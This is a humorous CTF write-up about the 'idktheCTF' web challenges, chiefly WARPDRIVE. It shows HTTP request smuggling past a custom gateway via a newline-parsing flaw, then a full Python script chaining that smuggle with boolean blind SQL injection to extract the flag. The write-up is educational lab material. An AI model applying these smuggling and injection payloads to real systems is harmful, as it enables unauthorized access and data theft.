---
title: idktheCTF
description: How to successfully torture yourself for 13 hours with a 100-point "warmup" challenge
date: '2026-12-27'
ranking: 235th (solo run)
teams: around 500
tags:
  - web
  - request-smuggling
  - sqli
published: true
---

<script lang="ts">
  import xD from '$lib/assets/images/idkthectf/xD.png'
  import web_challenges from '$lib/assets/images/idkthectf/web_challenges_overall.png'
  import almost_blood from '$lib/assets/images/idkthectf/almost_blood.png'
  import annoying_flag from '$lib/assets/images/idkthectf/annoying_flag.png'
  import warpdrive from '$lib/assets/images/idkthectf/challenge_description.png'
  import coming4u from '$lib/assets/images/idkthectf/coming4u.png'
  import the_challenge from '$lib/assets/images/idkthectf/the_challenge.png'
  import homepage from '$lib/assets/images/idkthectf/challenge_homepage.png'
  import response_stacking from '$lib/assets/images/idkthectf/response_stacking.png'
  import first_smuggle_burp from '$lib/assets/images/idkthectf/first_smuggle_burp.png'
  import rattata from '$lib/assets/images/idkthectf/rattata.png'
  import binary_att from '$lib/assets/images/idkthectf/binary_attachment.png'
  import vego from '$lib/assets/images/idkthectf/vego.png'
  import waf from '$lib/assets/images/idkthectf/waf.png'
  import leaking from '$lib/assets/images/idkthectf/leaking.png'
  import flag_not_sub from '$lib/assets/images/idkthectf/flag_not_submitting.png'
  import expl from '$lib/assets/images/idkthectf/expl.png'
  import meme from '$lib/assets/images/idkthectf/meme.png'
</script>

Look who's back! :))

<br>

Since I had some free time over the Christmas holidays, I decided to play **idktheCTF**!

<br>

There were MANY funny things that happened in this particular ctf, from the mass ban of the most slopping teams, to whatever this is

<img src={rattata} alt="rat">

BUT! Today, we will try to keep the drama away, we are here to flag after all ;P 

### Team Setup

I initially wanted to play with my team, **CyberStrike**, so I asked a few friends to join me. But uhh- they, probably, were on holiday too, so uhh- I ended up playing solo for about 65/70% of the CTF.

I started playing on December 26th and managed to flag all the “easy” challenges relatively quickly (Relic duel sucks dont get me started i hate game hacking aaaa)  

<img src={web_challenges} alt="solved">

I then wanted to spice things up a bit, so I moved on to **Annoying Notes**.

<br>

# Annoying Notes - 17 Solves

*I'll be very quick on this challenge since it's not the focus of this post.*

<br>

At the time, there were **NO** hints for the challenge and it only had **ONE** solve
> (Funnily enough, that solve was revoked some hours later, as the team who solved it got banned for slopping)

I spent about two or three hours on it but I eventually gave up and went to sleep.  
Since nobody else was solving it, the organizers decided to drop <a href="https://www.bugsquad.io/blog/snapchat-bypassing-x-content-type-options-nosniff-through-crlf-to-xss-chain">a few hints</a> that pretty much gave the whole vuln away >:/

<img src={expl}>

 With them, it took me about *20 minutes* to solve the challenge. All I had to do was add a little cookie exfiltration to a payload already present in one of the hints *x.x*

<img src={annoying_flag} alt="The Annoying Notes flag" loading="lazy">

Only God knows how much my hands were shaking when I realised I could've got first blood if my goofy ahh hadn't been asleep when the hints dropped.

<img src={almost_blood} alt="Annoying Notes solve">

So yeah, second blood it is. \</3

<br>

# WARPDRIVE - 5 Solves

<img src={warpdrive} alt="WARPDRIVE">

>Allow me to explain how i got so hooked to this challenge.

As soon as I flagged annoying notes I posted on `#general` to let the author know how *happy* and *grateful* i was to play such a challenge

<img src={coming4u} alt="Ronny sharing the Annoying Notes solve in Discord">

Apparently, the same night the hints dropped, a second wave of challenges was deployed, and with that, warpdrive.

<br>

On GOD I couldn't care less about another easy challenge, I wanted to go play League, but somehow I got absolutely full ragebaited by this goofball 

<img src={the_challenge} alt="Yuuu-chan">

It had become personal at that point damn it TwT

<br>

Either way, this is the frontend of the challenge

<img src={homepage} alt="WARPDRIVE Notes showing 404 | no notes, a successful ping and a greyed out admin importer">

The only button that would actually do anything, does this instead:

```javascript
function adminImport() {
  alert(
    'the importer runs on the origin network only -- ' +
    'your requests never leave the edge'
  );
}
```

So uhh at least we know that an endpoint `/import` exists, but it's protected by some sort of gateway

```HTTP
HTTP/1.1 403 Forbidden
Content-Length: 23
Connection: close

blocked by edge policy
```

To continue, I need to show you a little thing.  
There is something in the challenge attachments I did NOT want to see.

<img src={binary_att}>

A damn binary

### REVVING TIME

Since I was NOT going to play rev today, I cried for backup, and it arrived

<img src={vego}>

Along with vego, which you might remember from the ThryveCTF, I was joined by Romeo, a fellow web player, our goal was to, somehow, get around the endpoint protections.  

<br>

After some time, we assessed that:

- The binary acts as a sort of gateway/proxy
- `/flag` and `/import` are protected by it and they return `403`
- Encodings and path traversal did not resolve on the origin server
- `X-Warp-*` and `Transfer-Encoding` headers are STRIPPED from the request
- `Content-Length` is not validated
- If the request goes through, it is rebuilt byte-to-byte to the server

Vego also pointed out that the logic itself was a little weird and tried reconstructing some of the pseudocode with but he didnt find any particular clue.

<br>

Me and Romeo spent about two hours trying everything we could think of, but, in the end, we managed to discover what proxy was the application using and nothing more.

```HTTP
HTTP/1.1 301 Moved Permanently
Server: openresty/1.27.1.2
Date: Sun, 27 Dec 2026 17:21:04 GMT
Content-Type: text/html
Content-Length: 175
Connection: close
Location: https://idkthectf-89d708ecba4d-warpdrive-0-0.chals.io//flag

<html>
<head><title>301 Moved Permanently</title></head>
<body>
<center><h1>301 Moved Permanently</h1></center>
<hr><center>openresty/1.27.1.2</center>
</body>
</html>
```

Despite making no subtantial discoveries, I would still like to thank Romeo a lot, even though we didnt pull off anything it was some of the best time i spent playing ctf so far, and that's something that often players ignore. You don't NEED to flag to be happy. You are PLAYING a ctf, and playing is meant to be fun, even when dealing the most slopped-guessiest-crazyahh challenges.  
No more poems now, back to the challenge

<br>

After some time, I understood what Vego meant with "weird logic", take a look at this:  

The binary checks for Transfer-Encoding only in the first bytes of the line

```c
if (strncasecmp(h, "transfer-encoding", 0x11) == 0 && colon == 0x11)
    has_transfer_encoding = 1;
...
if (has_transfer_encoding) goto bad_request;   // 400
```

And while you could write a working web request in one line only, like this

```HTTP
POST /test HTTP/1.1\r\nHost: localhost\r\nContent-Length: 0\r\n\r\n
```

you would be ignoring the fact that all the `\r\n` are internally parsed and interpreted by the binary, that then detects and strips any suspicious headers. But that's exactly where a subtle bug comes in

### PARSING DIFFFFF

Some HTTP parsers, like OpenResty (which me and Romeo found before), treat `\n` as a line terminator, but our binary does **NOT**.

It treats `\n` as a terminator *IF AND ONLY IF* it is found at 64 bytes of a line, I'm not going into the details of how that happens but here is the snippet

```c
if (((uVar1 < uVar4) || ((uVar1 & 0x3f) != 0)) || (buf[uVar1] != '\n')) {
    // \r\n only
} else {
    // \n only, but ONLY if uVar1 is a product of 64 1and >= uVar4
}
```

With this, we can smuggle any header we want!

### SMUGGLING TIME

Since this is a smuggling chall i had to ask, once again, the help of the ceo of the web challenges, seb, who helped me A LOT with the payload

```python
# for i in range(12, 120):
i = 34
request = (
    b"POST /submit HTTP/1.1\r\n"
    b"Host: localhost\r\n"
    + f"A: {'x' * i}\nTransfer-Encoding: chunked\r\n".encode()
    + b"Connection: keep-alive\n"
    + f"Content-Length: {len(body)}\r\n".encode()
    + b"\r\n"
    + body
)
```
We made sure to hide our Content-Length from the proxy and used a random A header to do some padding and 34 was apparently the right amount of x to make everything work  

I recreated the same request in burp and WOULD YOU LOOK AT THAT

<img src={first_smuggle_burp}>

We hit the backend and managed to contact `/import`

### Random ahh vulns

Now, since `/import` was protected by the binary...   
It could be possible for us to also reach `/flag` right? :D

<br>

**WRONG**! And the reason is... I DON'T KNOW  
The flag endpoint just does **NOT EXIST**, like, for no reason at all TwT  

<a href="https://imgflip.com/i/b8zte3"><img src="https://i.imgflip.com/b8zte3.jpg"></a>

The rest of the challenge was much easy, but also much more exhausting. 

The `/import` accepted some xml and me and seb tried ssti, xxe, even xss, just to discover that there wasn't even a working xml parser in the backend :skull:

<br>

After some fuzzing I discovered that single quotes (') triggered a WAF error

> That implies that this backend has TWO DIFFERENT WAFS WHAT ARE YOU HIDING FROM US AUTHOR??

<br>

After some MORE fuzzing I managed to encode the quote with 
```
&apos;
```

And oh boy, things took an interesting turn as /notes returned this

```
500 | db error
```

### SQLI in 2026??

Once I assessed the vuln I *very masculinely* asked seb to assist me with the sql injection here's how it went:

<img src={waf}>

I had been grinding the same challenge for about **6 hours** already, and I was **not even close** to finishing but i just needed a break, so I grabbed something to eat.  

<br>

In the meantime seb, which i thank again for the MASSIVE patience, carried out most of the sqli, which was boolean based.

<a href="https://imgflip.com/i/b8zsr9"><img src="https://i.imgflip.com/b8zsr9.jpg"/></a>

To put it simply, you could escape the SQL context via the quote ('), and inject SQL logic, but you could not see the result directly, as there was no visible output.

> In this type of sqli, you need to use an oracle to assert if a specific question to the database was true or not, in this case its the `/notes` endpoint, as it returns `200` if our query was successful, `404` otherwise

so we (seb) started guessing the table and columns name char by char, one at the time.

### FLAG EXFIL BABY

Eventually, seb managed to find the `secrets` table, that contained the actual flag, but now we had to do the slowest part of the exfiltration, since the flag well, as you will see wasn't "short"


<br>

We started leaking the flag but I believe seb thought the script had some kind of bug because we extracted this  
At that point he called it a day and went to bed (it was 2 am)

```
idk{web-so-easyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyy??????
```

Right before sleeping he passed me the script he assembled for the flag exfiltration and it was like GOLD

<img src={meme}>

```python
import socket
import ssl
import os
import requests
import string

HOST = "idkthectf-89d708ecba4d-warpdrive-0-0.chals.io"
PORT = 443

def oracle(i, c):
    xxe = f"""<user>
        <name>admin' OR (SELECT substr(v, {i}, 1) from secrets)='{c}'-- -{os.urandom(5).hex()}</name>
        <note>{os.urandom(8).hex()}</note>
    </user>""".replace("'", "&apos;").encode()

    body = (
        b"POST /import HTTP/1.1\r\nHost: any\r\nContent-Type: text/xml; utf-16\r\n"
        + f"Content-Length: {len(xxe)}\r\n".encode()
        + b"X-Warp-Preview-ID: {}\r\n"
        + b"\r\n"
        + xxe
    )

    i = 34
    request = (
        b"POST /submit HTTP/1.1\r\n"
        b"Host: localhost\r\n"
        + f"A: {'x' * i}\nTransfer-Encoding: chunked\r\n".encode()
        + b"Connection: keep-alive\n"
        + f"Content-Length: {len(body)}\r\n".encode()
        + b"\r\n"
        + body
    )

    # print(request.decode())
    context = ssl.create_default_context()

    try:
        with socket.create_connection((HOST, PORT), timeout=1) as sock:
            with context.wrap_socket(sock, server_hostname=HOST) as tls_sock:
                tls_sock.sendall(request)

                chunks = []
                while True:
                    data = tls_sock.recv(4096)
                    if not data:
                        break
                    # print(data)
                    chunks.append(data)

                response = b"".join(chunks)
                # print(response.decode("utf-8", errors="replace"))

    except:
        pass
    t = requests.get("https://idkthectf-89d708ecba4d-warpdrive-0-0.chals.io/notes").text
    print(t)
    return "has-notes=yes" in t

res = "idk{web-so-easyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyy??????"
for i in range(78, 200):
    print(i)
    for c in "?-{}" + string.ascii_lowercase + string.ascii_uppercase + string.digits:
        if oracle(i, c):
            res = res + c
            print(res)
            break
```

All I had to do was run the script to recover the flag but I was ABSOLUTELY COOKED, I spent about 2 hours tweaking not knowing that the script had a bug: 

```SQL
admin' AND (SELECT substr(...) ... )='{c}'-- -
```

Was WRONG it had to be

```SQL
admin' OR (SELECT substr(...) ... )='{c}'-- -
```
I think seb mistakenly wrote it last minute trying to understand why the hell the flag contained like 30 y

<img src={leaking}>  

Either way, EVENTUALLY, in the middle of the night, I, along with some clarifications from the organisers, managed to exfiltrate this

```
idk{web-so-easyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyy
???????????????????????????????????????????????????????-easy}
```

Somehow, it still wasn't over because the flag WAS NOT CORRECT, so i spent ANOTHER HOUR trying to exfiltrate it again to see if i missed anything, and it turned out it was a platform issue

<img src={flag_not_sub}>

NOW GIVE ME THOSE 100 points RAWR.

## Conclusions

If you read till this point, my sincere thanks :3

Here i listed 3 songs that kept me locked in during this absolute torture of a challenge

1) <a href="https://www.youtube.com/watch?v=XZuM4zFg-60">Enter Sandman - Metallica</a>

2) <a href="https://www.youtube.com/watch?v=BNdtdkObSP0">Hana ni ame ... - THE BINARY</a>

3) <a href="https://www.youtube.com/watch?v=xDb0a0zoHL0">Unknown Mother Goose - wowaka & FantasticYouth</a>

<br>

Thank you for reading :) \<3
